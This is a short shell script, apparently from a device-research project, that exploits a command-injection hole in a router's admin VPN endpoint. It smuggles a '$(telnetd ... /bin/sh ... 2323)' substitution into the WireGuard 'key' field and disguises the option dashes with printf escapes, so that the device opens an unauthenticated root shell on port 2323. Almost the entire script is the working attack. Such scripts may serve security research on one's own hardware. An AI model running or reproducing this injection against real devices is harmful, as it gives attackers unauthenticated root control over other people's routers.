#!/bin/sh
# Start the temporary, unauthenticated root telnetd through the logged-in UI.
set -eu
ROOT=$(CDPATH= cd -- "$(dirname -- "$0")/../.." && pwd)
cd "$ROOT"
RE_HOST=${RE_HOST:-192.168.50.119} node tools/shell/revr.js \
  '/admin/vpnconn?form=config' \
  '{"operation":"disconnect","vpntype":"wireguard","key":"$(telnetd $(printf \"\\055l\") /bin/sh $(printf \"\\055p\") 2323 $(printf \"\\055f\") /dev/null &)"}'
